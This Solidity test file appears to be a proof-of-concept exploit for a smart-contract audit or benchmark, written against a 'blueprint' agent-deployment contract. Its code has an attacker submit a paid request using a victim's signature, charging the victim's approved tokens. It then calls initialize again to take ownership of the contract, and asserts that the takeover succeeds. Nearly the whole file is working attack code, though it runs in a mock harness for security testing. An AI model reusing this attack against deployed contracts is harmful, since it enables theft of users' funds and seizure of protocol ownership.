// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9014_L07_r2 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    uint256 internal victimPk = 0xB0B;
    address internal victim;

    function _setup() internal {
        victim = vm.addr(victimPk);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sigPath() internal {
        string memory proposal = "proposal-data";
        string memory url = "app.crestal.network";
        bytes32 pid = keccak256("pid-sig-path");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _sigPath();

        // Attacker attempts to reinitialize and seize ownership
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeCall(blueprint.initialize, ()));
        assertTrue(ok, "reinitialize bypass failed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}

